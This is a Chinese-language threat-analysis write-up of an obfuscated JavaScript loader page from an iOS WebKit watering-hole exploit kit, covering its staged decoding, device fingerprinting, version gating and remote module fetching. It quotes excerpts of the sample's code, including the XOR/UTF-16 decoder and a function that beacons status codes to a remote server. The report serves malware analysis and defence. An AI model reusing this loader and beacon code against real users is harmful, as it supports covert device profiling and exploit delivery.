# [sample] APT_Coruna_RouteSelector_202609_396309c6（Coruna iOS 漏洞套件高混淆 JS 路由加载器分析）

* **攻击类型**：APT 浏览器水坑漏洞利用链 · 零可见 DOM 文本高混淆 UTF-16/Base64/XOR 路由分发器
* **活跃时间与地区**：2026-09-05 首次捕获（`MalwareBazaar_Live`）；归属于 `Coruna` iOS WebKit 水坑多阶段 JS 载荷链（原文未披露具体受害设备数、地区分布与涉案金额）。
* **涉事软件与样本**：
  * **恶意家族与平台**：`Coruna-iOSEK` / Web（面向移动端浏览器/WebKit 运行环境；与上游水坑引流页 `d3c3542a` 等关联同族行动）。
  * **原始文件名与体积**：`coruna-route-selector.html` / 实测落盘 HTML 为 `47,987` 字节（旧档案表头记为 `47,873` 字节）。
  * **页面与脚本混淆特征**：`<head>` 含 `Cache-Control: no-cache, no-store, must-revalidate`、`Pragma: no-cache`、`Expires: 0` 与 `<meta property="og:determiner" content="auto" />`；页面无可见 DOM 元素、无表单、无密码输入框；内嵌 `%u` UTF-16 百分号编码解码器（`XBAWQPF6`）、Base64 压缩字典与 SHA-256 哈希索引加载器（`globalThis.qqIQ_K`）、XOR 字符还原、异步 `XMLHttpRequest` 模块拉取（`WqN68k` / `XBAWQPFL`）及 `self.setTimeout(..., 10)` 定时触发。
  * **实样哈希与本地样本总库路径**：
    * 完整 SHA-256：`396309c6770d009f9642e5b6d09528a18cecea59a873b8fb0fbf5f7cfc8e0579`。
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Coruna-iOSEK_396309c6770d_396309c6770d009f9642e5b6d09528a18cecea59a873b8fb0fbf5f7cfc8e0579.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Coruna-iOSEK_396309c6770d009f.html`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：无界面水坑页面加载与缓存禁用

* **行为序列与强迫交互**：
  1. 目标浏览器访问或通过上游水坑页隐蔽 `iframe` 加载 `coruna-route-selector.html`。
  2. 页面 `<head>` 声明 `Cache-Control: no-cache, no-store, must-revalidate`、`Pragma: no-cache` 与 `Expires: 0`，禁止浏览器缓存载荷脚本；`<body>` 中仅包含单一 `<script type="text/javascript">` 标签，无任何可见文本、按钮或输入表单。
* **真实诱骗原话 / 界面文案**：页面为零可见 DOM 文本的纯脚本载体，未向用户展示任何界面文案或诱导提示。

#### 阶段 2：多层字符解码与动态运行器释放

* **行为序列与强迫交互**：
  1. 页面加载后 `self.setTimeout(..., 10)` 触发入口函数 `XBAWQPFG()`；内联解码器 `XBAWQPF6()` 先将 32 位整数数组拆字节拼接为 `%u` UTF-16 百分号编码并通过 `unescape()` 还原入口路径字符串。
  2. 脚本同时执行 `new Function(atob(...))` 在 `globalThis.qqIQ_K` 注册内置运行时加载器，该加载器内部实现 SHA-256 哈希计算与 `MM` Base64 模块映射表，将 XOR 还原后的索引键转换为远端模块路径。
* **真实诱骗原话 / 界面文案**：无面向用户的界面文案。

#### 阶段 3：设备环境指纹探测与版本路由门控

* **行为序列与强迫交互**：
  1. `XBAWQPFG()` 读取 `navigator.platform` 与 `navigator.userAgent` 并调用 `XBAWQPFA.init(...)` 进行运行环境检查；若 `XBAWQPFA.Pn()` 返回真则抛出异常中止执行。
  2. 接着校验环境版本号字段 `XBAWQPFA.Yn.Dn`：低于 `130000` 直接返回状态码 `1001` 退出；达到 `160000` 及以上时调用 `XBAWQPFA.On()` 并检测 `XBAWQPFA.Yn.Nn`，命中则提前返回 `1003`。
  3. 通过 `XBAWQPFA.Yn.Jn()` 后，脚本依次检查 `XBAWQPFA.Yn.Vn` 下的多组能力标志位（`cdzUWv`、`CuWYyV`、`uYchn4`、`PhADXx`、`Rq2zQU`），匹配对应分支后调用 `globalThis.qqIQ_K.WqN68k(...)` 按需加载对应模块。
* **真实诱骗原话 / 界面文案**：无面向用户的界面文案。

#### 阶段 4：异步远程模块拉取与状态码回传

* **行为序列与强迫交互**：
  1. 内部加载器 `WqN68k` 通过 `XMLHttpRequest` 动态构造带随机查询参数的 URL 请求拉取次级模块，并在最多 20 次循环中调用 `f.kr()` 与 `HA()` 执行后续逻辑。
  2. 最终由 `XBAWQPFL(z)` 将执行结果状态码（`0`、`1001`、`1003`、`1000`）经 `XMLHttpRequest` 异步回传至服务端；注：本 HTML 本体内未以明文形式存储解码前的外部 C2 域名与远端漏洞利用载荷，具体目标站与漏洞链需结合动态解密执行判定。
* **真实诱骗原话 / 界面文案**：无面向用户的界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **HTML 头部防缓存与 UTF-16 `%u` 解码器**（节选自实样 `396309c6770d009f...html`）：
```html
<head>
<meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
<meta http-equiv="Pragma" content="no-cache" />
<meta http-equiv="Expires" content="0" />
<meta property="og:determiner" content="auto" />
</head>
```
```javascript
function XBAWQPFo(z){z=z.toString(16).toLowerCase();return 1===z.length&&(z="0"+z),z}
function XBAWQPF6(z){return z.reduce((B,f)=>{let I;const J=255&f,H=(4278190080&f)>>24&255,N=(16711680&f)>>16&255;var c=(I="%u",I+=XBAWQPFo((65280&f)>>8&255),I+=XBAWQPFo(J),I+="%u",I+=XBAWQPFo(H),I+=XBAWQPFo(N),unescape(I));return B+c},"")}
function XBAWQPFS(){return XBAWQPF6([1664364334,825713209,811807329,942760805,842151736,1630615907,825635122,929379385,1697919792,808596535,1831745589,1781427817,115])}
```

* **版本阈值校验、分支路由与 `XMLHttpRequest` 状态回传逻辑**：
```javascript
function XBAWQPFL(z){var B=XBAWQPF6([]);if(""!==B){const f=XBAWQPFv.Ot(B);f&&(B=new XMLHttpRequest,z=f+[118,44,116].map(I=>String.fromCharCode(I^73)).join("")+z,B.open([38,36,53].map(I=>String.fromCharCode(I^97)).join(""),z,!0),B.send())}}
```
```javascript
async function XBAWQPFG(){
  var z=navigator.platform;const B=navigator.userAgent;
  if(await XBAWQPFA.init(XBAWQPF6([]),XBAWQPFS(),XBAWQPF6([1450318206,1987379560,3610382020,438896096,1386507409,2830790480,3528261977,3997750155]),Array(!1)[0],Array(!1)[0],z,B),XBAWQPFA.Pn())throw Error("");
  if(13E4>XBAWQPFA.Yn.Dn)return 1001;
  if(16E4<=XBAWQPFA.Yn.Dn){try{await XBAWQPFA.On()}catch(I){return 1001}if(XBAWQPFA.Yn.Nn)return 1003}
  try{await XBAWQPFA.Jn()}catch(I){return 1001}
  ...
}
self.setTimeout(async function(){try{const z=await XBAWQPFG();XBAWQPFL(0===z?0:1001===z?1001:1E3===z?1E3:1003===z?1003:z)}catch(z){try{XBAWQPFL(1E3)}catch(B){}}},10);
```

* **XOR-56 字符还原与无明文外链结构**：
  * 全文通过 `String.fromCharCode(I^56)`（及 `^48`、`^67`、`^73`、`^77`、`^97` 等多组常量异或）隐藏模块索引名与 HTTP 方法名（如 `[38,36,53]` 异或 `97` 为 `GET`），`atob(...)` 内部脚本亦采用整数常量异或与 SHA-256 哈希查表隐藏载荷 URL。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增外部抓取网页报告（样本来源池：`MalwareBazaar_Live`；关联母事件档案：`wiki/[APT攻击] APT Campaigns/[APT] 2026在野iOS18.5-18.6.2 WebKit水坑多阶段JS载荷链与iPad桌面模式指纹门控案.md`）。
* **真实下载样本**：
  * `Coruna-iOSEK` `coruna-route-selector.html`（来源池：`MalwareBazaar_Live` · 首次捕获：`2026-09-05`）
    * 完整 SHA-256：`396309c6770d009f9642e5b6d09528a18cecea59a873b8fb0fbf5f7cfc8e0579`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Coruna-iOSEK_396309c6770d_396309c6770d009f9642e5b6d09528a18cecea59a873b8fb0fbf5f7cfc8e0579.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Coruna-iOSEK_396309c6770d009f.html`
    * 本地解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/396309c6770d009f/396309c6770d009f9642e5b6d09528a18cecea59a873b8fb0fbf5f7cfc8e0579.html`
